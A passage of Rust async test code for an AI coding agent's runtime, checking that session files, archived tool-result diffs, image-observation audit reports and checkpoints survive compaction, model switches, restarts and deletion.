    std::fs::write(
        workspace
            .join(".deep-code/sessions")
            .join(format!("{}.json", id.as_str())),
        encoded,
    )
    .unwrap();
    let assert_intact = |entries: &[Arc<crate::SessionEntry>]| {
        let details: Vec<_> = entries
            .iter()
            .flat_map(|entry| match &entry.kind {
                crate::EntryKind::Assistant { exchanges, .. } => exchanges.as_slice(),
                _ => &[],
            })
            .filter(|exchange| exchange.call.id.starts_with("existing_edit_"))
            .map(|exchange| exchange.result.as_ref().unwrap().details.as_ref().unwrap())
            .collect();
        assert_eq!(details.len(), EDITS);
        for (index, (actual, expected)) in details.iter().zip(&expected).enumerate() {
            assert!(
                *actual == expected,
                "unsourced detail {index} lost its only complete copy"
            );
        }
    };

    let loaded = store.load(&id).unwrap();
    assert_intact(&loaded.entries);
    let session = crate::Session::from_entries(loaded.entries.clone());
    assert_intact(session.entries());
    let runtime = AgentRuntime::from_session_record(
        ScriptedClient::new(vec![ok_turn()]),
        ToolRegistry::default(),
        loaded,
        store.clone(),
        AgentConfig::builtin(),
    );
    assert_intact(&runtime.live_snapshot().await.unwrap().record.entries);
    let mut receiver = runtime.submit_user("continue with a short reply").await;
    for event in drain(&mut receiver).await {
        match event {
            RuntimeEvent::SessionUpdated { save_error, .. } => assert!(save_error.is_none()),
            RuntimeEvent::Error { message, .. } => panic!("{message}"),
            _ => {}
        }
    }
    assert_eq!(runtime.flush_session().await, None);
    runtime.shutdown().await;
    assert_eq!(runtime.last_save_error(), None);
    let saved = store.load(&id).unwrap();
    assert_intact(&saved.entries);
    let resumed = AgentRuntime::from_session_record(
        ScriptedClient::new(Vec::new()),
        ToolRegistry::default(),
        saved,
        store.clone(),
        AgentConfig::builtin(),
    );
    resumed.shutdown().await;
    assert_eq!(resumed.last_save_error(), None);
    assert_intact(&store.load(&id).unwrap().entries);
}

#[tokio::test]
async fn a_long_patch_turn_keeps_all_results_and_recoverable_archived_details() {
    const STEPS: usize = 150;
    const CALLS_PER_STEP: usize = 4;
    const EDITS: usize = STEPS * CALLS_PER_STEP;
    assert!(STEPS < MAX_TURN_STEPS as usize);
    let directory = tempfile::tempdir().unwrap();
    let workspace = directory.path().canonicalize().unwrap();
    let original = format!("{}TAIL0", "x".repeat(7_500));
    std::fs::write(workspace.join("minified.txt"), &original).unwrap();
    let mut scripts: Vec<_> = (0..STEPS)
        .map(|step| {
            let mut events: Vec<_> = (0..CALLS_PER_STEP)
                .map(|slot| {
                    let index = step * CALLS_PER_STEP + slot;
                    AgentEvent::ToolCallDelta {
                        delta: indexed_tool_call_delta(
                            slot as u32,
                            &format!("edit_{index}"),
                            "apply_patch",
                            &serde_json::json!({
                                "path": "minified.txt",
                                "old": format!("TAIL{}", index % 2),
                                "new": format!("TAIL{}", (index + 1) % 2),
                            })
                            .to_string(),
                        ),
                    }
                })
                .collect();
            events.push(AgentEvent::finish("tool_calls"));
            events
        })
        .collect();
    scripts.push(ok_turn());
    let config = AgentConfig {
        model: DEEPSEEK_V4_PRO.into(),
        ..AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_new_session(
        ScriptedClient::new(scripts),
        crate::workspace_tools::workspace_tool_registry(workspace.clone()).unwrap(),
        "system",
        &workspace,
        &config,
    )
    .unwrap()
    .with_permission_mode(SharedPermissionMode::new(
        crate::execution_policy::PermissionMode::AcceptEdits,
    ));
    let mut receiver = runtime
        .submit_user("Make these small edits in one turn")
        .await;
    let (mut completed, mut finished, mut compacted) = (0, false, false);
    let (mut first_live_details, mut last_live_details) = (None, None);
    while let Some(event) = receiver.recv().await {
        match event {
            RuntimeEvent::ToolCallFinished { result, .. } => {
                assert_eq!(result.status, ToolResultStatus::Success);
                assert!(result.content.text().len() < 100);
                let details = result.details.unwrap();
                if completed == 0 {
                    // This diff fits the per-result limit. Only the sum of
                    // many small edits can force it into archived storage.
                    assert_eq!(details["details_storage"]["inline_truncated"], false);
                    assert_eq!(details["details_storage"]["complete"], true);
                    assert!(details["edit"]["diff"].as_str().unwrap().len() > 15_000);
                    let mut original_details = details.clone();
                    original_details
                        .as_object_mut()
                        .unwrap()
                        .remove("details_storage");
                    first_live_details = Some(original_details);
                }
                last_live_details = Some(details);
                completed += 1;
            }
            RuntimeEvent::SessionUpdated { save_error, .. } => {
                assert!(save_error.is_none(), "{save_error:?}");
            }
            RuntimeEvent::Error { message, .. } => panic!("{message}"),
            RuntimeEvent::CompactionApplied { .. } => compacted = true,
            RuntimeEvent::TurnFinished { .. } => finished = true,
            _ => {}
        }
    }
    assert_eq!(completed, EDITS);
    assert!(finished);
    assert!(!compacted, "the current user's whole turn must stay intact");
    assert_eq!(
        std::fs::read_to_string(workspace.join("minified.txt")).unwrap(),
        original
    );
    let id = runtime.session_id().await.unwrap();
    assert_eq!(runtime.flush_session().await, None);
    runtime.shutdown().await;
    assert_eq!(runtime.last_save_error(), None);
    let store = crate::JsonSessionStore::for_workspace(&workspace).unwrap();
    let saved = store.load(&id).unwrap();
    let exchanges: Vec<_> = saved
        .entries
        .iter()
        .flat_map(|entry| match &entry.kind {
            crate::EntryKind::Assistant { exchanges, .. } => exchanges.as_slice(),
            _ => &[],
        })
        .collect();
    assert_eq!(exchanges.len(), EDITS);
    for (index, exchange) in exchanges.iter().enumerate() {
        assert_eq!(exchange.call.id, format!("edit_{index}"));
        assert_eq!(
            exchange.result.as_ref().unwrap().status,
            ToolResultStatus::Success,
            "every completed edit must survive restart"
        );
    }
    assert!(
        serde_json::to_vec_pretty(&saved).unwrap().len()
            < crate::session_store::MAX_SESSION_FILE_BYTES as usize
    );
    let first = exchanges[0]
        .result
        .as_ref()
        .unwrap()
        .details
        .as_ref()
        .unwrap();
    let source = &first["details_storage"];
    assert_eq!(source["inline_truncated"], true);
    assert_eq!(source["complete"], true);
    assert!(source["error"].is_null());
    assert_eq!(first["edit"]["path"], "minified.txt");
    assert_eq!(first["edit"]["added"], 1);
    assert_eq!(first["edit"]["removed"], 1);
    assert_eq!(first["edit"]["truncated"], true);
    assert_eq!(
        exchanges[EDITS - 1].result.as_ref().unwrap().details,
        last_live_details,
        "recent diffs should retain their complete previews"
    );

    // Follow the advertised source through the actual tool, including its
    // byte cursor, so a saved path that merely looks correct cannot pass.
    let tools = crate::workspace_tools::workspace_tool_registry(workspace.clone()).unwrap();
    let mut cursor = 0u64;
    let mut recovered = String::new();
    loop {
        let crate::tool::ToolRunOutcome::Result { result } = tools
            .run_tool_call(
                crate::tool::ToolCall::new(
                    "read_archived_details",
                    "read_file",
                    serde_json::json!({"path": source["path"], "start_byte": cursor}),
                ),
                None,
            )
            .await
            .unwrap()
        else {
            panic!("an archived details source must be readable without approval");
        };
        assert_eq!(result.status, ToolResultStatus::Success);
        let page: serde_json::Value = serde_json::from_str(&result.content.text()).unwrap();
        for line in page["lines"].as_array().unwrap() {
            recovered.push_str(line["text"].as_str().unwrap());
        }
        let Some(next) = page["next_start_byte"].as_u64() else {
            break;
        };
        assert!(next > cursor, "continuation must make progress");
        cursor = next;
    }
    assert_eq!(
        serde_json::from_str::<serde_json::Value>(&recovered).unwrap(),
        first_live_details.unwrap(),
        "archiving must preserve the complete original diff"
    );
    assert_eq!(source["original_bytes"], recovered.len());
    assert_eq!(
        runtime.live_snapshot().await.unwrap().record.entries,
        saved.entries,
        "an idle snapshot must not resurrect discarded previews"
    );
    let resumed = AgentRuntime::from_session_record(
        ScriptedClient::new(Vec::new()),
        ToolRegistry::default(),
        saved,
        store,
        config,
    );
    assert_eq!(
        resumed.session_messages().await,
        runtime.session_messages().await
    );
    resumed.shutdown().await;
    assert_eq!(resumed.last_save_error(), None);
}

#[tokio::test]
async fn repeated_image_attachments_after_compaction_keep_distinct_reports_and_warnings() {
    let directory = tempfile::tempdir().unwrap();
    let workspace = directory.path().canonicalize().unwrap();
    let source = workspace.join("same.gif");
    std::fs::write(&source, b"GIF89a-same-asset").unwrap();
    let config = AgentConfig {
        model: DEEPSEEK_V4_PRO.into(),
        ..AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_new_session(
        ScriptedClient::new(std::iter::repeat_with(ok_turn).take(32).collect()),
        ToolRegistry::default(),
        "system",
        &workspace,
        &config,
    )
    .unwrap();
    for _ in 0..3 {
        let mut receiver = runtime.submit_user("plain context").await;
        drain(&mut receiver).await;
    }
    folded(compact(&runtime, None).await);
    let mut observed = Vec::new();
    for _ in 0..2 {
        let mut receiver = runtime
            .submit_user(UserTurn::with_images("observe", vec![source.clone()]))
            .await;
        let events = drain(&mut receiver).await;
        let image = events
            .iter()
            .find_map(|event| match event {
                RuntimeEvent::ImageRequestPrepared { images, .. } => {
                    assert_eq!(images.len(), 1, "archived sources must not resend pixels");
                    Some(images[0].clone())
                }
                _ => None,
            })
            .expect("fresh image request is reported");
        assert!(image.included);
        assert!(
            image.observation_id.is_some(),
            "session observations must have stable identity"
        );
        observed.push(image);
        for index in 0..3 {
            let mut receiver = runtime.submit_user("plain follow-up").await;
            let events = drain(&mut receiver).await;
            let warned = events.iter().any(|event| matches!(event,
                RuntimeEvent::Warning { message } if message.contains("image observations unavailable")
            ));
            assert_eq!(
                warned,
                index == 0,
                "only the first historical omission warns"
            );
        }
        folded(compact(&runtime, None).await);
    }
    assert_eq!(
        observed[0].image, observed[1].image,
        "the source asset is intentionally identical"
    );
    assert_eq!(
        (observed[0].message_index, observed[0].block_index),
        (observed[1].message_index, observed[1].block_index),
        "compaction reuses wire positions"
    );
    assert_ne!(observed[0].observation_id, observed[1].observation_id);
    let id = runtime.session_id().await.unwrap();
    runtime.shutdown().await;
    let store = crate::JsonSessionStore::for_workspace(&workspace).unwrap();
    let saved = store.load(&id).unwrap();
    let reports: Vec<_> = saved
        .turns
        .iter()
        .flat_map(|turn| &turn.image_requests)
        .flat_map(|request| &request.images)
        .collect();
    assert_eq!(
        reports.len(),
        4,
        "unchanged history must not expand every later turn's audit"
    );
    assert_eq!(reports[0].observation_id, observed[0].observation_id);
    assert_eq!(reports[1].observation_id, observed[0].observation_id);
    assert_eq!(reports[2].observation_id, observed[1].observation_id);
    assert_eq!(reports[3].observation_id, observed[1].observation_id);

    // Restore the persisted identities and attach the same asset again at the
    // same compacted wire position. It must still be a fresh observation.
    let resumed = AgentRuntime::from_session_record(
        ScriptedClient::new(vec![ok_turn()]),
        ToolRegistry::default(),
        saved,
        store,
        config,
    );
    let mut receiver = resumed
        .submit_user(UserTurn::with_images("observe again", vec![source]))
        .await;
    let events = drain(&mut receiver).await;
    let image = events
        .iter()
        .find_map(|event| match event {
            RuntimeEvent::ImageRequestPrepared { images, .. } => images.first(),
            _ => None,
        })
        .unwrap();
    assert!(image.observation_id.is_some());
    assert!(
        observed
            .iter()
            .all(|prior| prior.observation_id != image.observation_id)
    );
    resumed.shutdown().await;
}

#[tokio::test]
async fn image_report_retention_stays_bounded_across_explicit_model_changes_and_compaction() {
    const TURNS: usize = 160;

    #[derive(Debug)]
    struct ImageBatchTool(crate::ImageAsset);
    #[async_trait::async_trait]
    impl Tool for ImageBatchTool {
        type Params = AutoEchoParams;
        fn name(&self) -> &str {
            "read_file"
        }
        fn description(&self) -> &str {
            "Returns a batch of image observations."
        }
        async fn run(
            &self,
            _: Self::Params,
            _: &crate::tool::ToolCx,
        ) -> Result<crate::tool::ToolOutput, ToolError> {
            let mut content = Content::from_text("observed image batch");
            // Each occurrence needs its own audit identity, even when all
            // pixels are identical. Request limits omit the excess images.
            for _ in 0..128 {
                content.push_image(self.0.clone());
            }
            Ok(crate::tool::ToolOutput::observations(content))
        }
    }

    struct ImageBatchClient {
        calls: Mutex<usize>,
        models: Arc<Mutex<Vec<String>>>,
    }
    #[async_trait::async_trait]
    impl LlmClient for ImageBatchClient {
        fn provider_name(&self) -> &'static str {
            "retention-regression"
        }
        fn model(&self) -> &str {
            "retention-regression"
        }
        async fn stream_chat(&self, request: ChatRequest) -> AgentResult<AgentEventStream> {
            let ordinary = !request.tools.is_empty();
            if ordinary {
                self.models.lock().unwrap().push(request.model.clone());
            }
            let image_turn = ordinary
                && request.messages.last().is_some_and(|message| {
                    message.role == crate::Role::User
                        && message.content.text() == "debug image observations"
                });
            let events = if image_turn {
                let call_id = {
                    let mut calls = self.calls.lock().unwrap();
                    *calls += 1;
                    format!("capture-{calls}")
                };
                vec![
                    AgentEvent::ToolCallDelta {
                        delta: tool_call_delta(&call_id, "read_file", "{}"),
                    },
                    AgentEvent::finish("tool_calls"),
                ]
            } else {
                // Compaction's tool-less handover receives a short summary.
                ok_turn()
            };
            let stream = try_stream! {
                for event in events {
                    yield event;
                }
            };
            Ok(Box::pin(stream))
        }
    }

    let directory = tempfile::tempdir().unwrap();
    let workspace = directory.path().canonicalize().unwrap();
    let asset = crate::image::snapshot_bytes(
        &workspace,
        include_bytes!("../image/tests/fixtures/red.png"),
    )
    .unwrap();
    let source = asset.path();
    let models = Arc::new(Mutex::new(Vec::new()));
    let mut tools = ToolRegistry::default();
    tools.register(ImageBatchTool(asset)).unwrap();
    let config = AgentConfig {
        model: DEEPSEEK_V4_PRO.into(),
        ..AgentConfig::builtin()
    };
    let mut runtime = AgentRuntime::with_new_session(
        ImageBatchClient {
            calls: Mutex::new(0),
            models: models.clone(),
        },
        tools,
        "system",
        &workspace,
        &config,
    )
    .unwrap();
    for index in 0..TURNS {
        let input = if index % 2 == 0 {
            UserTurn::with_images("debug image observations", vec![source.clone()])
        } else {
            UserTurn::new("debug this separate architecture")
        };
        let expected_model = if index % 2 == 0 {
            DEEPSEEK_FLASH
        } else {
            DEEPSEEK_V4_PRO
        };
        runtime.config.model = expected_model.to_string();
        let mut receiver = runtime.submit_user(input).await;
        let events = drain(&mut receiver).await;
        assert!(
            events.iter().any(|event| matches!(event,
                RuntimeEvent::ImageRequestPrepared { model, images, .. }
                    if model == expected_model && !images.is_empty()
            )),
            "turn {index} must exercise the image projection on {expected_model}"
        );
        assert!(
            !events.iter().any(|event| matches!(
                event,
                RuntimeEvent::Error { .. }
                    | RuntimeEvent::SessionUpdated {
                        save_error: Some(_),
                        ..
                    }
            )),
            "turn {index} must keep saving successfully"
        );
        if index % 4 == 3 {
            folded(compact(&runtime, None).await);
            assert!(runtime.state.lock().await.session.entries().len() <= 8);
            assert_eq!(
                runtime.flush_session().await,
                None,
                "save after compacting turn {index}"
            );
        }
    }
    assert!(
        models
            .lock()
            .unwrap()
            .iter()
            .any(|model| model == DEEPSEEK_FLASH)
    );
    assert!(
        models
            .lock()
            .unwrap()
            .iter()
            .any(|model| model == DEEPSEEK_V4_PRO)
    );
    let id = runtime.session_id().await.unwrap();
    assert_eq!(runtime.flush_session().await, None);
    runtime.shutdown().await;
    let store = crate::JsonSessionStore::for_workspace(&workspace).unwrap();
    let saved = store.load(&id).unwrap();
    assert_eq!(
        saved.turns.len(),
        TURNS,
        "report retention must not remove turn identity"
    );
    assert!(
        saved.entries.len() <= 8,
        "transcript compaction must already have run"
    );
    let body = store.export(&id).unwrap();
    assert!(
        body.len() < 2 * 1024 * 1024,
        "image audits must not become an irreducible storage log: {} bytes",
        body.len()
    );
    assert!(
        !saved.turns.last().unwrap().image_requests.is_empty(),
        "retain the newest model-switch report"
    );
    assert!(
        saved
            .turns
            .iter()
            .map(|turn| turn.image_reports_omitted)
            .sum::<u64>()
            > 0,
        "the stress case must actually exercise the independent audit budget"
    );
    assert!(
        !saved.image_projection_state.is_empty(),
        "latest projection state is retained independently of archived audit reports"
    );
    let retained_images = |record: &crate::SessionRecord| {
        record
            .turns
            .iter()
            .flat_map(|turn| &turn.image_requests)
            .map(|request| request.images.len())
            .sum::<usize>()
    };
    let audit_before_resume = retained_images(&saved);
    let omitted_before_resume = saved
        .turns
        .iter()
        .map(|turn| turn.image_reports_omitted)
        .sum::<u64>();
    let resumed = AgentRuntime::from_session_record(
        ImageBatchClient {
            calls: Mutex::new(0),
            models: Arc::new(Mutex::new(Vec::new())),
        },
        ToolRegistry::default(),
        saved,
        store.clone(),
        config,
    );
    let mut receiver = resumed
        .submit_user("debug this separate architecture")
        .await;
    let events = drain(&mut receiver).await;
    assert!(events.iter().any(|event| matches!(event,
        RuntimeEvent::ImageRequestPrepared { model, images, .. }
            if model == DEEPSEEK_V4_PRO && !images.is_empty()
    )));
    assert!(
        !events.iter().any(|event| matches!(event,
            RuntimeEvent::Warning { message } if message.contains("image observations unavailable")
        )),
        "restoring a trimmed audit must not replay unchanged historical omissions"
    );
    assert_eq!(resumed.flush_session().await, None);
    resumed.shutdown().await;
    let restored = store.load(&id).unwrap();
    assert_eq!(restored.turns.len(), TURNS + 1);
    assert!(restored.turns.last().unwrap().image_requests.is_empty());
    assert_eq!(
        retained_images(&restored),
        audit_before_resume,
        "deduplication must use the independent latest projection state after resume"
    );
    assert_eq!(
        restored
            .turns
            .iter()
            .map(|turn| turn.image_reports_omitted)
            .sum::<u64>(),
        omitted_before_resume
    );
}

#[tokio::test]
async fn checkpoint_cleanup_during_an_open_session_fences_the_shutdown_save() {
    let temp = tempfile::tempdir().unwrap();
    let runtime = AgentRuntime::with_new_session(
        ScriptedClient::new(vec![ok_turn()]),
        ToolRegistry::default(),
        "system",
        temp.path(),
        &AgentConfig::builtin(),
    )
    .unwrap()
    .with_checkpoints(temp.path(), &mut Vec::new());
    drain(&mut runtime.submit_user("save a turn").await).await;
    assert!(runtime.flush_session().await.is_none());
    let id = runtime.session_id().await.unwrap();
    let store = crate::JsonSessionStore::for_workspace(temp.path()).unwrap();
    assert_eq!(store.load(&id).unwrap().checkpoints.len(), 1);
    store.delete(&id).unwrap();
    runtime.shutdown().await;
    assert!(runtime.last_save_error().unwrap().contains("was deleted"));
    assert!(store.load(&id).is_err());
    assert!(
        crate::CheckpointStore::new(temp.path())
            .unwrap()
            .list()
            .unwrap()
            .is_empty()
    );
}
